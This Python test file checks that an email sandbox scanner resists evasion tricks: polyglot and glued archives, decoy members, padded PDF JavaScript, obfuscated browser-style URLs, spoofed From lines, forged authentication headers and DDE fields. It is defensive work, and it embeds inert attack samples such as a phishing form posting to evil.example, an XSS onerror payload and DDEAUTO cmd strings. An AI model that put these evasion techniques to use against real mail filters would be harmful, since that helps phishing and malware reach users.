"""Tricks a sender can use to make a scanner look the other way.

Every case here was demonstrated against an earlier version by an independent
review. The common rule they enforce: content that was not examined must
never produce a plain "clean" verdict, and how a file is read must not be
decided by a detail the sender controls.
"""

import struct
import time
import zipfile
import zlib
from email.message import EmailMessage

import pytest
from conftest import codes, make_zip, phishing_mail

from mailsandbox.analysis.documents import _find_dde, analyze_ooxml, analyze_pdf
from mailsandbox.analysis.filetype import sniff
from mailsandbox.analysis.htmlsafe import sanitize_mail_html
from mailsandbox.analysis.mailchecks import header_findings, parse_auth_results
from mailsandbox.analysis.urls import assess_link, assess_links, parse_html
from mailsandbox.findings import all_findings, compute_verdict

EXE = b"MZ" + b"\x00" * 100


def verdict(node, truncated=False):
    return compute_verdict(all_findings(node), incomplete=truncated)["level"]


def mail_with(attachment: bytes, filename: str, *, first_headers=(), subject="Rechnung") -> bytes:
    msg = EmailMessage()
    for name, value in first_headers:
        msg[name] = value
    msg["From"] = "x@firma.example"
    msg["To"] = "y@example.org"
    msg["Subject"] = subject
    msg.set_content("siehe Anhang")
    msg.add_attachment(attachment, maintype="application", subtype="octet-stream", filename=filename)
    return msg.as_bytes()


# -- 1. steering the content sniffer ------------------------------------------

@pytest.mark.parametrize("subject", ["Rechnung %PDF-Export", "%PDF-1.4"])
def test_pdf_marker_in_headers_does_not_hide_the_mail(analyze, subject):
    root = analyze(mail_with(make_zip({"Rechnung.pdf.exe": EXE}), "r.zip", subject=subject), "upload")
    assert root["type"]["kind"] == "eml"
    assert "name.double-extension" in codes(root)


@pytest.mark.parametrize("header", ["DKIM-Signature", "Authentication-Results", "ARC-Seal", "Reply-To", "X-Spam-Flag"])
def test_mail_is_recognised_whatever_header_comes_first(analyze, header):
    data = mail_with(make_zip({"Rechnung.pdf.exe": EXE}), "r.zip", first_headers=[(header, "v=1; a=b")])
    assert sniff(data).kind == "eml"
    assert "name.double-extension" in codes(analyze(data, "nachricht"))


def test_eml_extension_forces_mail_analysis(analyze):
    # Leading blank lines, and a first line that is no header at all.
    assert "yara.EICAR_Testdatei" in codes(analyze(b"\r\n\r\n  \n" + phishing_mail(), "weitergeleitet.eml"))
    odd = analyze(b"Kein Header\n" + phishing_mail(), "weitergeleitet.eml")
    assert "email" in odd, "the .eml extension alone must trigger mail analysis"


def test_zip_with_pdf_marker_in_first_member_is_still_unpacked(analyze):
    blob = make_zip({"a.txt": b"%PDF-1.4 nur Text", "Rechnung.pdf.exe": EXE}, zipfile.ZIP_STORED)
    root = analyze(blob, "r.zip")
    assert root["type"]["kind"] == "zip" and "name.double-extension" in codes(root)


@pytest.mark.parametrize("html", [
    b"<!--" + b"x" * 5000 + b"--><form action=http://evil.example><input type=password></form>",
    b"<p>Bitte anmelden</p><img src=x onerror=alert(1)><input type=password>",
    "<html><body><input type=password></body></html>".encode("utf-16"),
])
def test_html_attachment_is_recognised(analyze, html):
    root = analyze(mail_with(html, "Rechnung.html"), "mail.eml")
    assert "html.attachment" in codes(root)
    assert verdict(root) in ("suspicious", "malicious")


def test_script_disguised_as_mail_is_still_an_executable_attachment(analyze):
    script = b"From: a@b.example\r\nTo: c@d.example\r\nSubject: x\r\n\r\ncalc.exe\r\n"
    for name in ("Rechnung.cmd", "Rechnung.hta"):
        assert "type.executable" in codes(analyze(mail_with(script, name), "mail.eml"))


def test_archive_appended_to_another_file_is_unpacked(analyze):
    polyglot = b"\x89PNG\r\n\x1a\n" + b"\x00" * 64 + make_zip({"Rechnung.pdf.exe": EXE})
    assert "name.double-extension" in codes(analyze(polyglot, "bild.png"))


def test_onenote_attachment_is_flagged(analyze):
    one = bytes.fromhex("e4525c7b8cd8a74daeb15378d02996d3") + b"\x00" * 64
    assert "type.onenote" in codes(analyze(mail_with(one, "Rechnung.one"), "mail.eml"))


# -- 2. unexamined content is never "clean" -----------------------------------

def test_decoy_files_do_not_hide_a_late_archive_member(analyze, tmp_path):
    members = {f"notiz{i:03}.txt": b"hallo" for i in range(150)}
    members["Rechnung.pdf.exe"] = EXE
    root = analyze(make_zip(members), "r.zip")
    assert {"archive.unchecked", "archive.unchecked-executable"} <= codes(root)
    assert verdict(root) == "suspicious"


def test_unsupported_compression_method_is_reported(analyze):
    blob = bytearray(make_zip({"Rechnung.exe": EXE * 50}))
    for signature, offset in ((b"PK\x03\x04", 8), (b"PK\x01\x02", 10)):
        pos = blob.find(signature)
        blob[pos + offset:pos + offset + 2] = struct.pack("<H", 9)  # Deflate64
    root = analyze(bytes(blob), "r.zip")
    assert {"archive.unchecked", "archive.unchecked-executable"} <= codes(root)


def test_two_archives_glued_together(analyze):
    glued = make_zip({"Rechnung.pdf.exe": EXE}) + make_zip({"harmlos.txt": b"hallo"})
    root = analyze(glued, "r.zip")
    assert {"archive.hidden-archive", "name.double-extension"} <= codes(root)


def test_opaque_archive_is_not_clean(analyze, tmp_path):
    from mailsandbox.analysis.core import Context, analyze_file

    ctx = Context(tmp_path / "o", tmp_path / "w", allow_render=False)
    root = analyze_file(ctx, b"7z\xbc\xaf\x27\x1c" + b"\x00" * 100, "daten.7z")
    assert ctx.truncated and "archive.not-unpacked" in codes(root)
    assert verdict(root, ctx.truncated) == "notice"


def test_decoy_links_do_not_hide_a_dangerous_one():
    links = [{"url": f"https://ok.example/{i}", "text": ""} for i in range(2000)]
    links.append({"url": "http://192.168.1.5/login", "text": "https://www.paypal.com/signin"})
    records, findings = assess_links(links)
    assert {"link.ip-host", "link.text-mismatch"} <= {f["code"] for f in findings}
    assert records[0]["host"] == "192.168.1.5", "flagged links are listed first"


def test_pdf_padding_does_not_hide_active_content():
    hidden = zlib.compress(b" " * 20_000_000 + b"<</OpenAction 5 0 R/S/JavaScript/JS(app.alert(1))>>")
    pdf = b"%PDF-1.5\n% stream\n1 0 obj<</Length 1>>\nstream\r\n" + hidden + b"\nendstream\n%%EOF"
    assert "pdf.auto-javascript" in {f["code"] for f in analyze_pdf(pdf, "a.pdf")[0]}


def test_pdf_beyond_budget_is_reported_incomplete():
    padding = b"1 0 obj<<>>\nstream\n" + zlib.compress(b" " * 100_000_000) + b"\nendstream\n"
    assert "pdf.too-large" in {f["code"] for f in analyze_pdf(b"%PDF-1.5\n" + padding * 5, "a.pdf")[0]}


# -- 3. links are read the way a browser reads them ----------------------------

@pytest.mark.parametrize("url", [
    "http:\\\\192.168.1.5\\login", "http:/192.168.1.5/", "https:192.168.1.5/login",
    "http://192.168.1.5./", "//192.168.1.5/x", "ht\ttp://192.168.1.5/", "http:///192.168.1.5/",
])
def test_browser_style_urls(url):
    record = assess_link({"url": url, "text": "https://www.paypal.com/signin"})
    assert record["host"] == "192.168.1.5"
    assert {"ip-host", "text-mismatch"} <= set(record["flags"])


def test_base_href_is_applied_to_relative_links():
    parsed = parse_html('<base href="http://192.168.1.5/"><a href="/login">Anmelden</a>')
    assert assess_links(parsed.links)[0][0]["flags"] == ["ip-host"]


# -- 5. sender checks ----------------------------------------------------------

@pytest.mark.parametrize("sender", [
    "service@paypal.com <x@evil.example>",
    "PayPal <service@paypal.com> <x@evil.example>",
])
def test_malformed_from_line_cannot_skip_the_spoof_check(sender):
    found = {f["code"] for f in header_findings({"from": sender})[1]}
    assert {"mail.malformed-from", "mail.display-name-spoof"} <= found


def test_authentication_results_ignore_sender_controlled_text():
    forged = 'mx.example.org; spf=pass smtp.mailfrom="dmarc=pass@evil.example"; dmarc=fail header.from=x.example'
    assert parse_auth_results([forged])["dmarc"] == "fail"
    nested = "mx.example.org; spf=fail (dmarc=pass) smtp.mailfrom=dmarc=pass.evil.example; dmarc=fail"
    assert parse_auth_results([nested]) == {"spf": "fail", "dkim": "", "dmarc": "fail"}


# -- 6. hostile input must not stall the analysis ------------------------------

@pytest.mark.parametrize("label,call", [
    ("pdf streams", lambda: analyze_pdf(b"%PDF-1.4\n" + b"stream\n" * 600_000, "a.pdf")),
    ("instrText", lambda: _find_dde(b"<w:instrText " * 300_000)),
    ("fldSimple", lambda: _find_dde(b"<w:fldSimple w:instr " * 200_000)),
    ("relationships", lambda: analyze_ooxml(make_zip({
        "[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document/>",
        "word/_rels/a.rels": b"<Relationship " * 300_000}), "a.docx")),
    ("html tags", lambda: parse_html("<a href=x " * 200_000)),
    ("sanitiser", lambda: sanitize_mail_html("<a href=" * 200_000)),
])
def test_pathological_input_finishes_quickly(label, call):
    started = time.monotonic()
    call()
    assert time.monotonic() - started < 5, f"{label} took too long"


def test_archive_members_respect_the_memory_budget(analyze):
    from mailsandbox.analysis import archives

    members = {f"teil{i}.bin": bytes([i]) * 40_000_000 for i in range(12)}  # 480 MB unpacked
    findings, unpacked = archives.unpack_zip(make_zip(members))
    assert sum(len(blob) for _, blob in unpacked) <= archives.MAX_ARCHIVE_BYTES
    assert "archive.unchecked" in {f["code"] for f in findings} or "archive.bomb" in {f["code"] for f in findings}


# -- 7. the hover target cannot be replaced or garbled -------------------------

def test_sender_cannot_supply_his_own_link_target_label():
    for html in ('<a data-href href="http://192.168.1.5/login">Bank</a>',
                 '<a DATA-HREF="https://www.paypal.com" href="http://192.168.1.5/login">Bank</a>'):
        document, _ = sanitize_mail_html(html)
        assert 'data-href="http://192.168.1.5/login"' in document
        assert "paypal" not in document.split("<body>")[1]
    document, _ = sanitize_mail_html('<a href="http://x.example" style="letter-spacing:-1em;text-indent:-99px">x</a>')
    assert "letter-spacing" not in document.split("<body>")[1] and "text-indent" not in document.split("<body>")[1]


def test_sender_supplied_image_data_is_not_passed_through():
    document, _ = sanitize_mail_html('<img src="data:image/webp;base64,AAAA"><img src="data:image/png;base64,AAAA">')
    assert "data:image" not in document.split("<body>")[1]


def test_dde_in_other_quoting_and_namespace():
    assert "DDEAUTO" in _find_dde(b"<x:fldSimple x:instr='DDEAUTO cmd /k calc'/>")
    assert "DDEAUTO" in _find_dde(b"<w:instrText> DD</w:instrText><w:r/><w:instrText>EAUTO cmd </w:instrText>")
    assert _find_dde(b"<w:t>Der DDE-Standard ist alt.</w:t>") == ""
